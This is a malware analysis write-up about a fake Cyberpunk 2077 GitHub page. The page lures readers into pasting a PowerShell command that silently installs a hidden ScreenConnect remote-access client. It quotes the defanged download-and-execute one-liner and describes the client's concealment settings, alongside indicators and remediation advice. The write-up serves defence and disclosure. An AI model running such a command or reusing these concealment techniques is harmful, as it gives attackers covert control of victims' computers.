# Fake Cyberpunk 2077 Installer on GitHub Deploys Hidden ScreenConnect Client for Unattended Remote Access

Category: infrastructure-setup-patterns  
Published: 2026-12-11  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/github-game-lure-hidden-screenconnect

A GitHub page offered the game Cyberpunk 2077 as a quick install. The reader was told to open PowerShell as administrator and paste one line. The script behind that line leads to no game. It is written to install a remote-control program without showing it and to hide it from the list of installed programs. The program is preset to call a server that has nothing to do with the game.

The program is ScreenConnect, a product that support teams use to work on computers from a distance. Nothing found here suggests that its maker, ConnectWise, did anything wrong. With it, whoever runs that server can see and control the computer whenever it is on and connected to the internet, even with nobody at the keyboard.

## What the reader sees

![GitHub repository page offering Cyberpunk 2077 with a Quick Install box that tells the reader to paste a command into PowerShell as administrator](images/65c4ffbd7a84.png)

*Screenshot\, 2026\-12\-11\. The GitHub page as a reader saw it\. The grey box covers an account name\. The host in the command is shown as it stood on the page\.*

The page has the name of the game, its picture and, further down, its system requirements. At the top is a box called "Quick Install (PowerShell)" with this command:

```
"game";iex (irm cmcfd[.]stream?t=setup)
```

The command fetches a script from the internet and runs it at once. The reader never sees the script. The box also promises that the game can be started from the desktop afterwards, but there it names a different game, Animal Crossing New Horizons. That suggests the text was reused from another page. A second GitHub page that named the same host, under the name of a Pokémon game, was already gone when Groundwork looked.

## What the command does

The first script was run once in a sandbox, where starting further programs was recorded and not carried out. It downloads a second, much longer script from the same host and tries to start it. The second script was read and not run. If it is started without administrator rights, it asks for them again and again until the reader agrees.

- **It downloads an installer and runs it without a window.** The address is on another host, `sc[.]cmcfd[.]us`. The option `/qn` tells Windows to show nothing during the installation.

![Terminal output of six lines between 3166 and 3231 of the second script](images/9eccd5cd12e5.png)

*Screenshot\. The second script\: the installer\'s address\, where it is saved and the options for a silent installation\. Selected lines\, address defanged\.*

- **It removes other ScreenConnect clients.** Once its own client is installed, the script looks for others, stops them and uninstalls them. It knows its own by a fixed code. A company's own support client would be removed too.

![Terminal output of eight lines between 2622 and 2634 of the second script](images/15c896d1de6b.png)

*Screenshot\. The second script\: clients other than its own are collected for removal\. Selected lines\.*

- **It hides its own client.** It sets a value in the Windows registry that keeps the program out of the list of installed programs.

![Terminal output of six lines between 2910 and 2927 of the second script](images/05d933ba9d03.png)

*Screenshot\. The second script\: the registry value that hides its own client from the list of installed programs\. Selected lines\.*

The second script changes no antivirus or firewall settings and adds no other way to start with Windows.

## What gets installed

The installer was downloaded and taken apart. It was not run.

It holds a ScreenConnect client, version 25.2.4.9229. The main programs inside and two of the libraries carry ConnectWise signatures that were valid when the files were signed. The other libraries and the setup helpers have no such signature. No sign of changed program code was found. The installer file around them has no signature, so the signatures say nothing about who chose its settings. Whether the signing certificates were revoked later was not checked, and the files were not compared with a copy from the maker.

![Terminal output showing a signing certificate of Connectwise\, LLC issued by DigiCert](images/c559a48c528e.png)

*Screenshot\. The signer of a program inside the installer\, and who issued the certificate\.*

The settings are what make it harmful here:

- **It calls one server.** The client is preset to `relay[.]cmcfd[.]us`, port 8041, for access without anyone present.

![Terminal output of the launch parameters in the installer](images/42f12f08f36d.png)

*Screenshot\. The installer\'s settings\: the server the client calls and the port\. Address defanged\, key left out\.*

- **It starts with Windows.** It is installed as a service with automatic start. Windows starts it again if it fails, and it also runs in Safe Mode with Networking.

![Terminal output of the service name and start type in the installer](images/749cb7efc264.png)

*Screenshot\. The installer\'s service entry\: start type 2 means automatic start\.*

- **It is set to show no sign on the screen.** The icon near the clock, the messages when someone connects and the banner that says the computer is being controlled are all switched off. In the program these are on unless someone turns them off.

![Terminal output of fifteen client settings that are all false](images/b61036124970.png)

*Screenshot\. The client\'s settings\: icon\, messages and banner are switched off\.*

The installer also adds parts that work with the Windows sign-in. They are a normal feature of the product, and nothing found here shows that they steal passwords.

On 2026-12-11 all three host names led to the same address, `185.161.209[.]195`.

## What to do

- If you ran the command, disconnect the computer from the network. Assume that someone else could see the screen, use the keyboard and copy files from the moment the command ran.
- From another, clean device, change the passwords you used or had saved on that computer, starting with e-mail and banking, and sign out all other sessions. Change the password you use to sign in to Windows as well.
- The program may not show in the list of installed programs. Look in the Windows services for `ScreenConnect Client (85bd2f1a18c85ac2)`. The code in brackets belongs to this client. Finding nothing does not prove that the computer is clean.
- The script leaves log files in `C:\Windows\Temp` whose names start with `cw_silent_` and `cw_msi_`. They show that it ran. In a company, keep a copy before the computer is set up again.
- Setting the computer up again is safer than removing the program, because whoever had access could have installed more.
- In a company, look for connections to the hosts in the indicator list and for that service name. If ScreenConnect is used for support there, compare the code with that of your own client, and check that your own client is still installed.
- A page that asks you to paste a command into PowerShell to get a game is not a way to get the game.

## How this was found

A Groundwork search for GitHub pages built like known lures read this page on 2026-12-05 and did not raise it. It was found on 2026-12-11, during a check of why that search had raised nothing. The search was then changed. Both the account's page and the repository date from 2026-12-05, and the domain `cmcfd[.]stream` was registered on 2026-12-01.

The scripts and the installer were downloaded from the first two hosts. The remote-control service on `relay[.]cmcfd[.]us`, port 8041, was not contacted. This page does not say who is behind it, what they did on any computer or how many people ran the command.

## Reading the indicators

- The three hosts are listed by what they do: the command in the README names the first, the second script names the second, and the settings in the installer name the third.
- The files are the first script, the second script as downloaded and as it was written to disk in the sandbox, and the installer. On a Windows computer the hash of the script on disk may differ.
- The installer had the same hash in both downloads on 2026-12-11. A server of this kind can build a new one for each download, so a different hash does not mean a different program.

## Indicators

4 indicators, listed in [indicators.csv](indicators.csv).

| Role | Count |
| --- | --- |
| delivery host | 1 |
| installer download host | 1 |
| lure repository | 1 |
| remote-access server | 1 |

## Files

| SHA-256 |
| --- |
| `80272404eb60b1e7f3f91b1590f86f73016d5295dead097181754eae6b46821c` |
| `b0bfdd4e4152c5a8ff46263e4fe3ef81bf4b1365471693fb53050e2d80e231c7` |
| `a2a8d42b3f18418c394af1e777bc346d324841b0b6daa5580085877a49ce5ab2` |
| `fe316d6dc918504afa5062c08a32dfd91a0518b3ef4b5d90d3f028810858addd` |
